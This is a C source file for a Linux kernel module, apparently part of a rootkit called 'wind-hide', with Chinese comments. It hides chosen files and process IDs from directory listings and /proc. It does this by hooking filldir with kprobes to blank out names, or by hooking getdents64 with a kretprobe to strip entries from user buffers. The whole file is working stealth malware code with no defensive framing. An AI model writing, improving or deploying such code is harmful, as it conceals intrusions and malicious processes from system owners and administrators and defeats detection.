#include <linux/kernel.h>
#include <linux/module.h>
#include <linux/kprobes.h>
#include <generated/uapi/linux/version.h>
#include <linux/namei.h>
#include <linux/fs.h>
#include <linux/string.h>
#include <linux/slab.h>
#include <linux/limits.h>
#include <linux/pid.h>
#include <linux/sched/task.h>
#include <linux/spinlock.h>
#include <asm/ptrace.h>
#include "process.h"
#include "compat.h"
#include "sym.h"
#define MAX_HIDDEN_FILES 16
#define MAX_HIDDEN_PIDS  64
static char  hidden_files[MAX_HIDDEN_FILES][NAME_MAX];
static int   hidden_file_count = 0;
static pid_t hidden_pids[MAX_HIDDEN_PIDS];
static int   hidden_pid_count = 0;
/*
 * hidden_files[] / hidden_pids[] 原来完全无锁：name_is_hidden() 在 kprobe /
 * filldir 热路径里读，而 hide_process()/unhide_all() 在进程上下文里写，
 * 并发时计数与数组会撕裂（数组越界、规则残留）。
 * 这里用一把 spinlock 把读写都串起来；kprobe 上下文是原子的，irqsave 可用。
 * 注意：注册 kprobe（ensure_registered）可能睡眠，必须在锁外做。
 */
static DEFINE_SPINLOCK(g_hide_lock);
static const char dot_name[] = ".";
static bool hide_enable = true;
module_param_named(hide_enable, hide_enable, bool, 0644);
MODULE_PARM_DESC(hide_enable, "1=启用文件/进程隐藏(默认), 0=只登记不挂探针");
static int hide_mode = 1;
module_param_named(hide_mode, hide_mode, int, 0644);
MODULE_PARM_DESC(hide_mode, "0=off 1=filldir 探针(默认) 2=getdents64 缓冲重写");
#define HIDE_MAX_PROBES 3
static struct kprobe kp_filldir[HIDE_MAX_PROBES];
static int kp_filldir_n;
u64 g_wind_hide_hits;
u64 g_wind_hide_calls;
u64 g_wind_hide_entry;
int g_wind_hide_probes;
static int filldir64_pre_handler(struct kprobe *p, struct pt_regs *regs);
static int hide_gd_install(void);
static int ensure_registered(void)
{
	static const char *const cands[] = { "filldir64", "filldir",
					     "compat_filldir" };
	int ret = -ENOENT;
	int i;
	if (!READ_ONCE(hide_enable))
		return 0;
	if (READ_ONCE(hide_mode) == 2)
		return hide_gd_install();
	if (READ_ONCE(hide_mode) <= 0)
		return 0;
	if (kp_filldir_n)
		return 0;
	ret = -ENOENT;
	for (i = 0; i < (int)ARRAY_SIZE(cands); i++)
	{
		struct kprobe *kp;
		if (kp_filldir_n >= HIDE_MAX_PROBES)
			break;
		kp = &kp_filldir[kp_filldir_n];
		memset(kp, 0, sizeof(*kp));
		kp->symbol_name = cands[i];
		kp->pre_handler = filldir64_pre_handler;
		if (register_kprobe(kp) == 0)
		{
			pr_info("[wind-hide] kprobe 挂在 %s addr=%px\n",
				cands[i], kp->addr);
			kp_filldir_n++;
			ret = 0;
		}
		else
		{
			pr_info("[wind-hide] kprobe 挂 %s 失败\n", cands[i]);
			memset(kp, 0, sizeof(*kp));
		}
	}
	g_wind_hide_probes = kp_filldir_n;
	return ret;
}
static bool name_is_hidden(const char *name, int namlen)
{
	int i;
	unsigned long flags;
	bool hit = false;

	spin_lock_irqsave(&g_hide_lock, flags);
	for (i = 0; i < hidden_file_count; i++)
	{
		if (namlen == (int)strlen(hidden_files[i]) &&
		    strncmp(name, hidden_files[i], namlen) == 0)
			{ hit = true; goto out; }
	}
	if (namlen > 0 && namlen <= 8)
	{
		char buf[16];
		long v;
		if (namlen >= (int)sizeof(buf))
			goto out;
		memcpy(buf, name, namlen);
		buf[namlen] = '\0';
		if (kstrtol(buf, 10, &v) == 0)
		{
			for (i = 0; i < hidden_pid_count; i++)
				if (hidden_pids[i] == (pid_t)v)
					{ hit = true; goto out; }
		}
	}
out:
	spin_unlock_irqrestore(&g_hide_lock, flags);
	return hit;
}
static int filldir64_pre_handler(struct kprobe *p, struct pt_regs *regs)
{
	const char *name;
	int namlen;
	(void)p;
#if defined(CONFIG_ARM64)
	name   = (const char *)regs->regs[1];
	namlen = (int)regs->regs[2];
#elif defined(CONFIG_X86_64)
	name   = (const char *)regs->rsi;
	namlen = (int)regs->rdx;
#else
	return 0;
#endif
	g_wind_hide_calls++;
	if (!name || namlen <= 0 || namlen >= NAME_MAX)
		return 0;
	if (name_is_hidden(name, namlen))
	{
		g_wind_hide_hits++;
		regs->regs[1] = (unsigned long)dot_name;
		regs->regs[2] = 1;
#if defined(CONFIG_X86_64)
		regs->rsi = (unsigned long)dot_name;
		regs->rdx = 1;
#endif
	}
	return 0;
}
struct hide_gd_args {
	void __user *buf;
	unsigned int count;
};
#define HIDE_GD_MAX 3
static struct kretprobe hide_gd_krp[HIDE_GD_MAX];
static int hide_gd_n;
static int hide_gd_entry(struct kretprobe_instance *ri, struct pt_regs *regs)
{
	struct hide_gd_args *a = (void *)ri->data;
	struct pt_regs *uregs;
	uregs = (struct pt_regs *)regs->regs[0];
	g_wind_hide_entry++;
	/*
	 * 只有 __arm64_sys_getdents64 这种 syscall wrapper 的 x0 才是
	 * pt_regs 指针；ksys_getdents64 / __se_sys_getdents64 的 x0 是
	 * fd 一个很小的整数，当指针解引用会直接 oops。
	 * 既然后面只挂 wrapper，这里再加一道高半区校验兜底。
	 */
	if ((unsigned long)uregs < 0xffff000000000000ULL)
		return 0;
	a->buf = (void __user *)uregs->regs[1];
	a->count = (unsigned int)uregs->regs[2];
	return 0;
}
static int hide_gd_validate(void __user *buf, long n, bool *valid)
{
	unsigned long pos = 0;
	int hidden = 0;
	*valid = false;
	while (pos + 19 <= (unsigned long)n) {
		u8 hdr[19];
		u16 reclen;
		int namlen;
		char name[NAME_MAX + 1];
		if (wind_copy_from_user_nofault(hdr,
				(const u8 __user *)buf + pos, sizeof(hdr)))
			return 0;
		reclen = *(u16 *)(hdr + 16);
		if (reclen < 20 || (reclen & 7) ||
		    pos + reclen > (unsigned long)n)
			return 0;
		namlen = (int)reclen - 19;
		if (namlen <= 0 || namlen > NAME_MAX)
			return 0;
		if (wind_copy_from_user_nofault(name,
				(const u8 __user *)buf + pos + 19, namlen))
			return 0;
		if (name[namlen - 1] != '\0')
			return 0;
		if (name_is_hidden(name, namlen - 1))
			hidden++;
		pos += reclen;
	}
	if (pos != (unsigned long)n)
		return 0;
	*valid = true;
	return hidden;
}
static int hide_gd_ret(struct kretprobe_instance *ri, struct pt_regs *regs)
{
	struct hide_gd_args *a = (void *)ri->data;
	long n = (long)regs_return_value(regs);
	unsigned long rpos = 0, wpos = 0;
	bool valid = false;
	int hidden;
	g_wind_hide_calls++;
	if (n <= 0 || !a->buf)
		return 0;
	if (!READ_ONCE(hidden_file_count) && !READ_ONCE(hidden_pid_count))
		return 0;
	if (current->tgid <= 1)
		return 0;
	hidden = hide_gd_validate(a->buf, n, &valid);
	if (!valid || hidden == 0)
		return 0;
	while (rpos + 19 <= (unsigned long)n) {
		u8 hdr[19];
		u16 reclen;
		int namlen;
		char name[NAME_MAX + 1];
		if (wind_copy_from_user_nofault(hdr,
				(const u8 __user *)a->buf + rpos, sizeof(hdr)))
			return 0;
		reclen = *(u16 *)(hdr + 16);
		namlen = (int)reclen - 19;
		if (wind_copy_from_user_nofault(name,
				(const u8 __user *)a->buf + rpos + 19, namlen))
			return 0;
		if (name_is_hidden(name, namlen - 1)) {
			g_wind_hide_hits++;
			rpos += reclen;
			continue;
		}
		if (wpos != rpos) {
			if (wind_copy_to_user_nofault((u8 __user *)a->buf + wpos,
					hdr, sizeof(hdr)) ||
			    wind_copy_to_user_nofault((u8 __user *)a->buf + wpos + 19,
					name, namlen))
				break;
		}
		wpos += reclen;
		rpos += reclen;
	}
	kh_regs_set_return_value(regs, wpos);
	return 0;
}
static const char *const hide_gd_syms[HIDE_GD_MAX] = {
	"__arm64_sys_getdents64",
	NULL,
	NULL,
};
static int hide_gd_install(void)
{
	int i;
	if (hide_gd_n)
		return 0;
	for (i = 0; i < HIDE_GD_MAX; i++) {
		struct kretprobe *krp;
		int ret;
		if (!hide_gd_syms[i])
			break;
		if (hide_gd_n >= HIDE_GD_MAX)
			break;
		krp = &hide_gd_krp[hide_gd_n];
		memset(krp, 0, sizeof(*krp));
		krp->kp.symbol_name = hide_gd_syms[i];
		krp->entry_handler = hide_gd_entry;
		krp->handler = hide_gd_ret;
		krp->data_size = sizeof(struct hide_gd_args);
		krp->maxactive = 32;
		ret = register_kretprobe(krp);
		if (ret == 0) {
			pr_info("[wind-hide] kretprobe 挂在 %s\n", hide_gd_syms[i]);
			hide_gd_n++;
		} else {
			pr_info("[wind-hide] kretprobe 挂 %s 失败 %d\n",
				hide_gd_syms[i], ret);
			krp->kp.addr = NULL;
		}
	}
	g_wind_hide_probes = hide_gd_n;
	return hide_gd_n ? 0 : -ENOENT;
}
int wind_hide_mode_get(void)
{
	return READ_ONCE(hide_mode);
}
int hide_file(const char *path)
{
	const char *base;
	int i;
	int ret;
	base = strrchr(path, '/');
	base = base ? base + 1 : path;
	if (strlen(base) >= NAME_MAX)
		return -EINVAL;
	{
	unsigned long flags;

	spin_lock_irqsave(&g_hide_lock, flags);
	if (hidden_file_count >= MAX_HIDDEN_FILES)
		{ spin_unlock_irqrestore(&g_hide_lock, flags); return -ENOSPC; }
	for (i = 0; i < hidden_file_count; i++)
		if (!strcmp(hidden_files[i], base))
			{ spin_unlock_irqrestore(&g_hide_lock, flags); return ensure_registered(); }
	strncpy(hidden_files[hidden_file_count++], base, NAME_MAX - 1);
	spin_unlock_irqrestore(&g_hide_lock, flags);
	}
	/* 注册探针可能睡眠，锁外做 */
	ret = ensure_registered();
	if (ret)
		pr_info("[wind-hide] hide_file(%s) 注册探针失败 ret=%d\n", base, ret);
	return ret;
}
int hide_process(pid_t pid)
{
	int i;
	int ret;
	unsigned long flags;
	bool dup = false;

	spin_lock_irqsave(&g_hide_lock, flags);
	for (i = 0; i < hidden_pid_count; i++) {
		if (hidden_pids[i] == pid) {
			dup = true;
			break;
		}
	}
	if (!dup) {
		if (hidden_pid_count >= MAX_HIDDEN_PIDS) {
			spin_unlock_irqrestore(&g_hide_lock, flags);
			return -ENOSPC;
		}
		hidden_pids[hidden_pid_count++] = pid;
	}
	spin_unlock_irqrestore(&g_hide_lock, flags);
	/* 注册探针可能睡眠，必须放在锁外 */
	ret = ensure_registered();
	pr_info("[wind-hide] hide_process(pid=%d) 探针 ret=%d 已登记=%d\n", pid, ret, hidden_pid_count);
	return ret;
}
/*
 * 回收已退出进程的隐藏登记。
 * hidden_pids[] 存的是数字 pid，name_is_hidden() 也按数字匹配 ——
 * pid 一旦被复用，就会把新进程（包括客户端自己）的 /proc/<pid> 一起抹掉；
 * 而且 64 个槽满了之后 hide_process() 恒返回 -ENOSPC，隐藏静默失效。
 */
int wind_hide_reap(void)
{
	int i = 0, j = 0, n = 0;
	unsigned long flags;
	pid_t snap[MAX_HIDDEN_PIDS];
	int cnt;

	/* 先在锁内取快照，存活检查（可能睡眠/拿 pid 引用）放到锁外 */
	spin_lock_irqsave(&g_hide_lock, flags);
	cnt = hidden_pid_count;
	if (cnt > MAX_HIDDEN_PIDS)
		cnt = MAX_HIDDEN_PIDS;
	memcpy(snap, hidden_pids, cnt * sizeof(snap[0]));
	spin_unlock_irqrestore(&g_hide_lock, flags);

	while (i < cnt) {
		pid_t p = snap[i];
		struct pid *pid = find_get_pid(p);
		bool alive = false;

		if (pid) {
			struct task_struct *t = get_pid_task(pid, PIDTYPE_PID);

			if (t) {
				alive = pid_alive(t);
				put_task_struct(t);
			}
			put_pid(pid);
		}
		if (alive) {
			snap[j++] = p;
		} else {
			n++;
		}
		i++;
	}

	spin_lock_irqsave(&g_hide_lock, flags);
	memset(hidden_pids, 0, sizeof(hidden_pids));
	memcpy(hidden_pids, snap, j * sizeof(hidden_pids[0]));
	hidden_pid_count = j;
	spin_unlock_irqrestore(&g_hide_lock, flags);

	if (n)
		pr_info("[wind-hide] 回收 %d 个已退出进程的隐藏登记 (剩 %d)\n",
			n, j);
	return n;
}

int unhide_all(void)
{
	while (hide_gd_n > 0) {
		struct kretprobe *krp = &hide_gd_krp[--hide_gd_n];
		unregister_kretprobe(krp);
		krp->kp.addr = NULL;
	}
	while (kp_filldir_n > 0)
		unregister_kprobe(&kp_filldir[--kp_filldir_n]);
	g_wind_hide_probes = 0;
	{
		unsigned long flags;

		/* 注销探针（可能睡眠）做完再清表，且清表必须与热路径读互斥 */
		spin_lock_irqsave(&g_hide_lock, flags);
		memset(hidden_files, 0, sizeof(hidden_files));
		memset(hidden_pids, 0, sizeof(hidden_pids));
		hidden_file_count = 0;
		hidden_pid_count = 0;
		spin_unlock_irqrestore(&g_hide_lock, flags);
	}
	return 0;
}
MODULE_LICENSE("GPL");
